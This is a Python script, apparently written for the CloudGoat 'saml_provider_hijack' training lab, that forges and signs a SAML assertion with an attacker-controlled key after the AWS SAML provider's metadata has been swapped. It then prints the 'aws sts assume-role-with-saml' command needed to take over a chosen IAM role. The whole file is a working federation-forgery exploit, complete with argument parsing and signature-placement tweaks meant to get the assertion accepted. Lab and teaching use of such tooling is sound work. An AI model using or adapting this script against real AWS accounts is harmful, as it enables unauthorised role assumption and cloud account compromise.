#!/usr/bin/env python3
"""
Forges a signed SAML assertion for the saml_provider_hijack CloudGoat scenario.

Once you control the private key behind whatever certificate the corp IdP's
SAML provider currently trusts (i.e. after you've pushed your own metadata
via `aws iam update-saml-provider`), this builds an assertion naming a target
role/provider pair and signs it with that key, ready to hand to
`aws sts assume-role-with-saml`.

Requires: pip install signxml lxml
"""
import argparse
import base64
import datetime
import uuid

from lxml import etree
from signxml import XMLSigner, methods
from signxml.algorithms import CanonicalizationMethod

SAML_NS = "urn:oasis:names:tc:SAML:2.0:assertion"
DS_NS = "http://www.w3.org/2000/09/xmldsig#"
NSMAP = {"saml": SAML_NS}


def build_assertion(role_arn, provider_arn, name_id, audience):
    now = datetime.datetime.now(datetime.timezone.utc)
    not_before = (now - datetime.timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%SZ")
    not_after = (now + datetime.timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%SZ")
    issue_instant = now.strftime("%Y-%m-%dT%H:%M:%SZ")

    assertion = etree.Element(
        "{%s}Assertion" % SAML_NS,
        nsmap=NSMAP,
        attrib={
            "ID": f"_{uuid.uuid4()}",
            "IssueInstant": issue_instant,
            "Version": "2.0",
        },
    )

    issuer = etree.SubElement(assertion, "{%s}Issuer" % SAML_NS)
    issuer.text = "https://corp-idp.cloudgoat.internal/metadata"

    subject = etree.SubElement(assertion, "{%s}Subject" % SAML_NS)
    name_id_el = etree.SubElement(
        subject,
        "{%s}NameID" % SAML_NS,
        Format="urn:oasis:names:tc:SAML:2.0:nameid-format:persistent",
    )
    name_id_el.text = name_id
    subject_confirmation = etree.SubElement(
        subject,
        "{%s}SubjectConfirmation" % SAML_NS,
        Method="urn:oasis:names:tc:SAML:2.0:cm:bearer",
    )
    etree.SubElement(
        subject_confirmation,
        "{%s}SubjectConfirmationData" % SAML_NS,
        attrib={"NotOnOrAfter": not_after, "Recipient": audience},
    )

    conditions = etree.SubElement(
        assertion,
        "{%s}Conditions" % SAML_NS,
        attrib={"NotBefore": not_before, "NotOnOrAfter": not_after},
    )
    audience_restriction = etree.SubElement(conditions, "{%s}AudienceRestriction" % SAML_NS)
    audience_el = etree.SubElement(audience_restriction, "{%s}Audience" % SAML_NS)
    audience_el.text = audience

    authn_statement = etree.SubElement(
        assertion, "{%s}AuthnStatement" % SAML_NS, attrib={"AuthnInstant": issue_instant}
    )
    authn_context = etree.SubElement(authn_statement, "{%s}AuthnContext" % SAML_NS)
    authn_context_class_ref = etree.SubElement(authn_context, "{%s}AuthnContextClassRef" % SAML_NS)
    authn_context_class_ref.text = "urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport"

    attribute_statement = etree.SubElement(assertion, "{%s}AttributeStatement" % SAML_NS)

    role_attr = etree.SubElement(
        attribute_statement,
        "{%s}Attribute" % SAML_NS,
        Name="https://aws.amazon.com/SAML/Attributes/Role",
    )
    role_value = etree.SubElement(role_attr, "{%s}AttributeValue" % SAML_NS)
    role_value.text = f"{role_arn},{provider_arn}"

    session_attr = etree.SubElement(
        attribute_statement,
        "{%s}Attribute" % SAML_NS,
        Name="https://aws.amazon.com/SAML/Attributes/RoleSessionName",
    )
    session_value = etree.SubElement(session_attr, "{%s}AttributeValue" % SAML_NS)
    session_value.text = name_id

    return assertion


def sign_assertion(assertion, key_pem, cert_pem):
    # Exclusive canonicalization, not signxml's default C14N 1.1: it's what AWS's own SAML
    # federation examples and most real-world IdPs/SPs use, and some SAML processors reject
    # a signature computed with a different canonicalization method even though the signed
    # bytes are otherwise equivalent.
    signed = XMLSigner(
        method=methods.enveloped,
        signature_algorithm="rsa-sha256",
        digest_algorithm="sha256",
        c14n_algorithm=CanonicalizationMethod.EXCLUSIVE_XML_CANONICALIZATION_1_0,
    ).sign(assertion, key=key_pem, cert=cert_pem)

    # NOTE (unverified against live AWS -- see cheat_sheet.md): the SAML core
    # spec requires a signed Assertion's <Signature> element to appear
    # immediately after <Issuer>, but signxml's enveloped signer appends it
    # as the assertion's last child. Relocate it defensively in case AWS STS
    # enforces strict element ordering; if `assume-role-with-saml` still
    # rejects the assertion, this is the first thing to inspect.
    sig = signed.find("{%s}Signature" % DS_NS)
    issuer_el = signed.find("{%s}Issuer" % SAML_NS)
    if sig is not None and issuer_el is not None:
        signed.remove(sig)
        issuer_el.addnext(sig)

    return signed


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--role-arn", required=True)
    parser.add_argument("--provider-arn", required=True)
    parser.add_argument("--name-id", default="attacker@cloudgoat.internal")
    parser.add_argument(
        "--audience",
        default="https://signin.aws.amazon.com/saml",
        help="Must match the role trust policy's SAML:aud condition",
    )
    parser.add_argument(
        "--key", required=True, help="Path to the attacker's PEM private key"
    )
    parser.add_argument(
        "--cert",
        required=True,
        help="Path to the attacker's PEM certificate (the one pushed via update-saml-provider)",
    )
    parser.add_argument(
        "--out", default="assertion.b64", help="Output file for the base64-encoded signed assertion"
    )
    args = parser.parse_args()

    assertion = build_assertion(args.role_arn, args.provider_arn, args.name_id, args.audience)

    with open(args.key, "rb") as f:
        key_pem = f.read()
    with open(args.cert, "rb") as f:
        cert_pem = f.read()

    signed = sign_assertion(assertion, key_pem, cert_pem)
    encoded = base64.b64encode(etree.tostring(signed)).decode()

    with open(args.out, "w") as f:
        f.write(encoded)

    print(f"[+] Signed assertion written (base64) to {args.out}")
    print("[+] Use it like:")
    print("    aws sts assume-role-with-saml --no-sign-request \\")
    print(f"      --role-arn {args.role_arn} \\")
    print(f"      --principal-arn {args.provider_arn} \\")
    print(f"      --saml-assertion file://{args.out}")


if __name__ == "__main__":
    main()
